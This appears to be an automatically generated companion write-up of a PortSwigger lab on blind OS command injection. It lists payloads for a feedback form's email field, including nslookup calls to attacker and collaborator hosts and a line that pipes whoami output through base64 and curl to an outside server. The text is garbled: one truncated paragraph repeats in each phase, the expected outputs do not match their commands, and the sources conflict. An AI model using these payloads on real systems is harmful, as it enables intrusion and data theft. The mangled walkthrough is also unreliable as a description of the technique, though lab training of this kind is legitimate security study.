# Blind OS command injection with out-of-band interaction

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-81CAA8CA00B42B87`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/OS-Command-Injection/OSCI-4/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/OS-Command-Injection/OSCI-4/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind OS command injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind OS command injection with out-of-band data exfiltration! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blind OS command injection with out-of-band data exfiltration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploition
- Exploition (command 2)
- Exploition (command 3)
- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

burpsuite, curl, nslookup

## Phases

### exploitation: Exploition

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| id%0a
```

**Expected:** output of our command in the response.

### exploitation: Exploition (command 2)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
& nslookup kgji2ohoyw.web-attacker.com &
```

**Expected:** output of our command in the response.

### exploitation: Exploition (command 3)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| nslookup mlbzz36dwstcsyzbzens1q48lzrtfj38.oastify.com%0a
```

**Expected:** output of our command in the response.

### exploitation: Exploitation (command 3)

Home page: In here, we can see there's a "Submit feedback" page: Let's try to submit one: Burp Suite HTTP history: When we clicked the "Submit feedback" button, it'll send a POST request to /feedback/submit, with parameter csrf, name, email, subject, message, and the response is an empty JSON data. Now, if the web application want to send an email to somewhere, it could be using a Linux command called mail. That being said, we can try to do OS command injection in the email parameter: We pipe (p

```bash
|| nslookup wyy9cdjn926m58clco02e0hiy945svgk.oastify.com%0a
```

**Expected:** wwwuser.kgji2ohoyw.web-attacker.com
...
|| whoami | base64 | curl -d @- wyy9cdjn926m58clco02e0hiy945svgk.oastify.com%0a
...
peter-yFl51e

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/OS-Command-Injection/OSCI-4/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/OS-Command-Injection/OSCI-4/README.md
- Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/OS-Command-Injection/OSCI-5/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
